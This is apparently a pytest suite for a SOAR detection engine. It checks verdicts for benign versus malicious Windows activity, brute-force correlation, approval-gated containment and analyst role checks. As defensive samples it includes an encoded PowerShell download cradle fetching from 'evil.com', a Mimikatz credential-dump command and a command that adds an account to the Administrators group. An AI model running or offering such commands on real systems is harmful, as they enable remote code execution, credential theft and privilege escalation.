"""
tests/test_mission4b_detection_safety.py
Mission 4B — Comprehensive Adversarial Verification, Context-Aware Detection Quality,
Stateful Correlation & SOAR Response Safety Test Suite.
"""

from __future__ import annotations

import base64
import json
import time
from typing import Any, Dict, Optional
import pytest
from starlette.testclient import TestClient

from soar.correlation import BruteForceCorrelator, brute_force_correlator
from soar.evaluation.ground_truth import (
    assert_ground_truth_isolation,
    split_ground_truth,
)
from soar.iam.bootstrap import bootstrap_iam
from soar.iam.db import get_iam_db
from soar.iam.rbac_service import RBACService
from soar.orchestrator import SOAROrchestrator
from soar.playbook_engine import WebshellExecutionPlaybook
from soar.rule_engine import RuleEngine
from soar.schemas import NormalizedAlert
from soc_dashboard.server import app, service


def make_alert(
    *,
    alert_id: str = "test-alert",
    event_id: str = "test-event",
    trace_id: str = "trace-01",
    correlation_id: str = "trace-01",
    timestamp: str = "2026-11-11T07:00:00Z",
    source: str = "wazuh",
    source_type: str = "wazuh",
    source_alert_id: str = "w-01",
    original_source: Optional[Dict[str, Any]] = None,
    rule_id: str = "92004",
    rule_level: int = 4,
    severity: str = "LOW",
    description: str = "Test alert",
    agent: str = "lab-agent",
    host: str = "lab-win-client",
    user: str = "system",
    ip: str = "192.168.1.10",
    process: str = "powershell.exe",
    parent_process: Optional[str] = None,
    command_line: Optional[str] = None,
    target_filename: Optional[str] = None,
    windows_event_id: Optional[str] = None,
    raw_event: Optional[Dict[str, Any]] = None,
    url_path: Optional[str] = None,
) -> NormalizedAlert:
    return NormalizedAlert(
        alert_id=alert_id,
        event_id=event_id,
        trace_id=trace_id,
        correlation_id=correlation_id,
        timestamp=timestamp,
        source=source,
        source_type=source_type,
        source_alert_id=source_alert_id,
        original_source=original_source or {},
        rule_id=str(rule_id),
        rule_level=str(rule_level),
        severity=severity,
        description=description,
        agent=agent,
        host=host,
        user=user,
        ip=ip,
        process=process,
        status="NORMALIZED",
        raw_event=raw_event or {},
        url_path=url_path,
        parent_process=parent_process,
        command_line=command_line,
        windows_event_id=windows_event_id,
        target_filename=target_filename,
    )


@pytest.fixture(autouse=True)
def reset_state():
    """Ensure clean state before each test."""
    brute_force_correlator.reset()
    bootstrap_iam()


@pytest.fixture
def auth_tokens():
    """Provides valid JWT tokens for both Tier 1 Analyst and Senior Analyst roles."""
    with get_iam_db() as db:
        # Create Tier 1 Junior Analyst
        try:
            RBACService.create_user(
                db,
                username="junior_test_analyst",
                email="junior@soc.local",
                password="JuniorPass123!",
                display_name="Junior Analyst",
                role_names=["TIER1_ANALYST"],
                must_change_password=False,
            )
        except Exception:
            pass

        # Create Senior Analyst / Super Admin
        try:
            RBACService.create_user(
                db,
                username="senior_test_analyst",
                email="senior_test@soc.local",
                password="SeniorPass123!",
                display_name="Senior Test Analyst",
                role_names=["TIER2_SENIOR_ANALYST", "SUPER_ADMIN"],
                must_change_password=False,
            )
        except Exception:
            pass

    client = TestClient(app)
    r_j = client.post("/api/v1/auth/login", json={"username": "junior_test_analyst", "password": "JuniorPass123!"})
    assert r_j.status_code == 200, f"Junior login failed: {r_j.text}"
    token_junior = r_j.json()["token"]

    r_s = client.post("/api/v1/auth/login", json={"username": "senior_test_analyst", "password": "SeniorPass123!"})
    assert r_s.status_code == 200, f"Senior login failed: {r_s.text}"
    token_senior = r_s.json()["token"]

    return {"junior": token_junior, "senior": token_senior}


# ==============================================================================
# 1. CONTEXT-AWARE WINDOWS PROCESS DETECTION & DE-ESCALATION TESTS
# ==============================================================================

class TestContextAwareProcessDetection:
    """Verifies that benign administrative and SIEM tools are not misclassified as malicious."""

    def test_active_response_cmd_de_escalated(self):
        """Active-response script execution (Rule 92004/92052) must be MONITOR (not KILL)."""
        engine = RuleEngine()
        alert = make_alert(
            alert_id="test-ar-01",
            rule_id="92004",
            rule_level=4,
            severity="LOW",
            description="Powershell process spawned Windows command shell instance",
            process="C:\\Windows\\System32\\cmd.exe",
            parent_process="C:\\Program Files (x86)\\ossec-agent\\wazuh-agent.exe",
            command_line='C:\\Windows\\system32\\cmd.exe /c ""C:\\Program Files (x86)\\ossec-agent\\active-response\\bin\\win-firewall-drop.cmd" delete 192.168.1.10"',
            host="lab-win-client",
        )
        dec = engine.evaluate(alert)
        assert dec.verdict == "MONITOR"
        assert dec.risk_score <= 20
        assert "SIEM_ACTIVE_RESPONSE" in dec.matched_patterns
        assert not dec.requires_approval

    def test_powershell_script_policy_probe_de_escalated(self):
        """Rule 92213 dropping __PSScriptPolicyTest_*.ps1 must NOT inherit level 15 as CRITICAL/KILL."""
        engine = RuleEngine()
        alert = make_alert(
            alert_id="test-policy-01",
            rule_id="92213",
            rule_level=15,
            severity="CRITICAL",
            description="PowerShell script dropped to temp directory",
            process="powershell.exe",
            target_filename="C:\\Users\\victim\\AppData\\Local\\Temp\\__PSScriptPolicyTest_5f6e.ps1",
            command_line="powershell.exe -ExecutionPolicy Bypass",
            host="lab-win-client",
        )
        dec = engine.evaluate(alert)
        assert dec.verdict == "MONITOR"
        assert dec.risk_score <= 15
        assert "POWERSHELL_POLICY_PROBE" in dec.matched_patterns
        assert not dec.requires_approval

    def test_benign_powershell_encoded_diagnostic_command(self):
        """Base64 encoded diagnostic echo commands must be de-escalated to INVESTIGATE (not KILL)."""
        engine = RuleEngine()
        # "Write-Output 'WAZUH-LAB-TEST'; Invoke-Expression 'Get-Date'" encoded in UTF-16LE Base64
        b64 = "VwByAGkAdABlAC0ATwB1AHQAcAB1AHQAIAAnAFcAQQBaAFUASAAtAEwAQQBCAC0AVABFAFMAVAAnADsAIABJAG4AdgBvAGsAZQAtAEUAeABwAHIAZQBzAHMAaQBvAG4AIAAnAEcAZQB0AC0ARABhAHQAZQAnAA=="
        alert = make_alert(
            alert_id="test-b64-echo",
            rule_id="92057",
            rule_level=12,
            severity="HIGH",
            description="Powershell base64 encoded command",
            process="powershell.exe",
            command_line=f"powershell.exe -EncodedCommand {b64}",
            host="lab-win-client",
        )
        dec = engine.evaluate(alert)
        assert dec.verdict == "INVESTIGATE"
        assert dec.risk_score <= 30
        assert "POWERSHELL_DIAGNOSTIC_ECHO" in dec.matched_patterns

    def test_genuine_malicious_encoded_download_cradle_retained_kill(self):
        """Real attack download cradles (IEX / DownloadString) must be evaluated as KILL with high risk."""
        engine = RuleEngine()
        evil_script = "IEX(New-Object Net.WebClient).DownloadString('http://evil.com/payload.ps1')"
        b64_evil = base64.b64encode(evil_script.encode("utf-16le")).decode("utf-8")
        alert = make_alert(
            alert_id="test-evil-b64",
            rule_id="100213",
            rule_level=12,
            severity="CRITICAL",
            description="Malicious PowerShell IEX download cradle executed",
            process="powershell.exe",
            command_line=f"powershell.exe -EncodedCommand {b64_evil}",
            host="lab-win-client",
        )
        dec = engine.evaluate(alert)
        assert dec.verdict == "KILL"
        assert dec.risk_score >= 85
        assert dec.requires_approval

    def test_mimikatz_credential_dump_retained_kill(self):
        """Rule 100212 with sekurlsa::logonpasswords must trigger KILL and CRITICAL severity."""
        engine = RuleEngine()
        alert = make_alert(
            alert_id="test-mimi",
            rule_id="100212",
            rule_level=12,
            severity="CRITICAL",
            description="Mimikatz credential dumping detected",
            process="powershell.exe",
            command_line="powershell.exe -c Invoke-Mimikatz -DumpCreds sekurlsa::logonpasswords",
            host="lab-win-client",
        )
        dec = engine.evaluate(alert)
        assert dec.verdict == "KILL"
        assert dec.risk_score >= 90
        assert dec.requires_approval

    def test_admin_group_change_not_blindly_blocking_unknown(self):
        """Rule 60154 (Administrators group change) must be INVESTIGATE without blocking unknown IP."""
        engine = RuleEngine()
        alert = make_alert(
            alert_id="test-group-01",
            rule_id="60154",
            rule_level=12,
            severity="HIGH",
            description="Administrators group member added",
            command_line="net localgroup administrators attacker /add",
            host="lab-win-client",
            ip="192.168.1.10",
        )
        dec = engine.evaluate(alert)
        assert dec.verdict == "INVESTIGATE"
        assert dec.risk_score <= 50
        assert dec.target != "unknown"


# ==============================================================================
# 2. STATEFUL SLIDING-WINDOW BRUTE-FORCE CORRELATION TESTS
# ==============================================================================

class TestStatefulBruteForceCorrelation:
    """Verifies stateful sliding-window correlation and containment thresholding."""

    def test_sliding_window_threshold_behavior(self):
        correlator = BruteForceCorrelator(threshold=5, window_seconds=60.0)
        ip = "192.168.1.100"
        user = "administrator"
        base_t = time.time()

        # Attempts 1 to 4: Must remain sub-threshold
        for i in range(1, 5):
            res = correlator.record_failed_attempt(ip, user, base_t + i)
            assert not res.is_brute_force, f"Attempt {i} unexpectedly breached threshold"
            assert res.failure_count == i

        # Attempt 5: Threshold reached -> triggers containment
        res5 = correlator.record_failed_attempt(ip, user, base_t + 5)
        assert res5.is_brute_force
        assert res5.failure_count == 5

        # Attempt 6+: Continues to trigger containment
        res6 = correlator.record_failed_attempt(ip, user, base_t + 6)
        assert res6.is_brute_force
        assert res6.failure_count == 6

    def test_window_expiration_prunes_stale_attempts(self):
        correlator = BruteForceCorrelator(threshold=5, window_seconds=10.0)
        ip = "10.0.0.50"
        t0 = 1000.0

        # 4 attempts at t0
        for _ in range(4):
            correlator.record_failed_attempt(ip, "admin", timestamp=t0)

        # 1 attempt 20 seconds later (outside 10s window) -> stale attempts pruned
        res = correlator.record_failed_attempt(ip, "admin", timestamp=t0 + 20.0)
        assert not res.is_brute_force
        assert res.failure_count == 1  # Reset to 1 fresh attempt

    def test_rule_engine_integration_with_correlator(self):
        """Rule 100200 evaluates to MONITOR for attempts 1-4 and BLOCK on attempt 5."""
        engine = RuleEngine()
        brute_force_correlator.reset()
        src_ip = "192.168.1.250"

        for i in range(1, 5):
            alert = make_alert(
                alert_id=f"bf-{i}",
                rule_id="100200",
                rule_level=5,
                severity="MEDIUM",
                description="SMB Login Failed",
                ip=src_ip,
                host="target-host",
            )
            dec = engine.evaluate(alert)
            assert dec.verdict == "MONITOR", f"Attempt {i} unexpectedly returned {dec.verdict}"
            assert not dec.requires_approval

        # 5th attempt breaches threshold
        alert5 = make_alert(
            alert_id="bf-5",
            rule_id="100200",
            rule_level=5,
            severity="MEDIUM",
            description="SMB Login Failed",
            ip=src_ip,
            host="target-host",
        )
        dec5 = engine.evaluate(alert5)
        assert dec5.verdict == "BLOCK"
        assert dec5.risk_score >= 80
        assert dec5.requires_approval


# ==============================================================================
# 3. RESPONSE SAFETY & ADVISORY-ONLY CONTAINMENT TESTS
# ==============================================================================

class TestResponseSafetyGuards:
    """Verifies that automated responses never execute destructive containment without human sign-off."""

    def test_orchestration_result_advisory_safety(self):
        orch = SOAROrchestrator()
        raw_evil = {
            "id": "evil-test-99",
            "timestamp": "2026-11-11T07:00:00Z",
            "rule": {
                "id": "100212",
                "level": 12,
                "description": "Mimikatz credential dumping",
            },
            "data": {
                "win": {
                    "eventdata": {
                        "image": "powershell.exe",
                        "commandLine": "powershell.exe sekurlsa::logonpasswords",
                    }
                }
            },
            "location": "lab-win-client",
        }
        res = orch.process_raw_alert(raw_evil, "wazuh", False, force=True)
        assert res.status == "PENDING_APPROVAL"
        rec = res.recommendation
        assert rec is not None
        assert rec["execution_mode"] == "recommendation_only"

        # Assert every proposed action is strictly non-executed and requires approval
        for act in rec["proposed_actions"]:
            assert act["executed"] is False
            assert act["requires_approval"] is True
            assert act["action"] in ("KILL", "BLOCK")

    def test_webshell_playbook_does_not_match_benign_sysmon(self):
        pb = WebshellExecutionPlaybook()
        alert = make_alert(
            alert_id="safe-ar",
            rule_id="92004",
            rule_level=4,
            description="Powershell process spawned Windows command shell instance",
            process="C:\\Windows\\System32\\cmd.exe",
            command_line='cmd.exe /c "win-firewall-drop.cmd delete 192.168.1.1"',
            host="vm4",
        )
        assert not pb.matches(alert)


# ==============================================================================
# 4. RBAC AUTHORIZATION & ANTI-SPOOFING APPROVAL TESTS
# ==============================================================================

class TestRBACApprovalSecurity:
    """Verifies that Junior Analysts cannot approve containment and identity spoofing is rejected."""

    def test_junior_analyst_forbidden_from_approving(self, auth_tokens):
        client = TestClient(app)
        headers_junior = {"Authorization": f"Bearer {auth_tokens['junior']}"}

        # Step 1: Create a pending approval
        app_rec = service.orchestrator.approval_store.create_request(
            event_id="evt-rbac-01",
            trace_id="tr-rbac-01",
            action="BLOCK",
            target="192.168.1.50",
            reason="Malicious SMB Brute Force",
            risk_score=85,
        )

        # Step 2: Junior attempts to approve -> Must get 403 Forbidden
        r_approve = client.post(
            f"/api/v1/approvals/{app_rec.approval_id}/decision",
            json={"decision": "APPROVED", "decision_note": "Junior trying to block"},
            headers=headers_junior,
        )
        assert r_approve.status_code == 403, f"Expected 403, got {r_approve.status_code}: {r_approve.text}"

    def test_senior_analyst_can_approve(self, auth_tokens):
        client = TestClient(app)
        headers_senior = {"Authorization": f"Bearer {auth_tokens['senior']}"}

        app_rec = service.orchestrator.approval_store.create_request(
            event_id="evt-rbac-02",
            trace_id="tr-rbac-02",
            action="BLOCK",
            target="192.168.1.55",
            reason="Malicious SMB Brute Force",
            risk_score=85,
        )

        r_approve = client.post(
            f"/api/v1/approvals/{app_rec.approval_id}/decision",
            json={"decision": "APPROVED", "decision_note": "Authorized Senior Analyst approval"},
            headers=headers_senior,
        )
        assert r_approve.status_code == 200, f"Expected 200, got {r_approve.status_code}: {r_approve.text}"
        data = r_approve.json()
        assert data["status"] == "SUCCESS"
        assert data["approval"]["status"] == "APPROVED"
        assert data["approval"]["approver"] == "senior_test_analyst"

    def test_client_cannot_spoof_approver_identity(self, auth_tokens):
        """Supplying 'approver': 'root' or 'admin' in body must be ignored in favor of authenticated JWT identity."""
        client = TestClient(app)
        headers_senior = {"Authorization": f"Bearer {auth_tokens['senior']}"}

        app_rec = service.orchestrator.approval_store.create_request(
            event_id="evt-rbac-03",
            trace_id="tr-rbac-03",
            action="KILL",
            target="powershell.exe",
            reason="Mimikatz Dump",
            risk_score=95,
        )

        # Attempt to spoof approver as 'system_admin_spoofed'
        r_spoof = client.post(
            f"/api/v1/approvals/{app_rec.approval_id}/decision",
            json={
                "decision": "APPROVED",
                "approver": "system_admin_spoofed",
                "analyst_id": "root_super_spoofed",
                "decision_note": "Spoof test",
            },
            headers=headers_senior,
        )
        assert r_spoof.status_code == 200
        # The stored approver must be the authenticated user ('senior_test_analyst'), not the spoofed string
        assert r_spoof.json()["approval"]["approver"] == "senior_test_analyst"


# ==============================================================================
# 5. GROUND-TRUTH ISOLATION TEST
# ==============================================================================

class TestGroundTruthIsolation:
    """Verifies that ground-truth labels are completely isolated from operational processing."""

    def test_split_and_assert_ground_truth_isolation(self):
        raw_labeled_record = {
            "id": "test-gt-999",
            "timestamp": "2026-11-11T07:00:00Z",
            "rule": {"id": "100200", "level": 5, "description": "SMB failed login"},
            "ground_truth": {
                "label": "true_positive",
                "scenario": "smb_bruteforce",
                "attack_technique": "T1110.001",
            },
            "data": {"srcip": "192.168.1.100"},
        }

        operational, sidecar = split_ground_truth(raw_labeled_record)
        assert sidecar is not None
        assert sidecar.label == "true_positive"
        assert sidecar.scenario == "smb_bruteforce"

        # Operational payload must have zero traces of ground_truth
        assert_ground_truth_isolation(operational)
        assert "ground_truth" not in operational
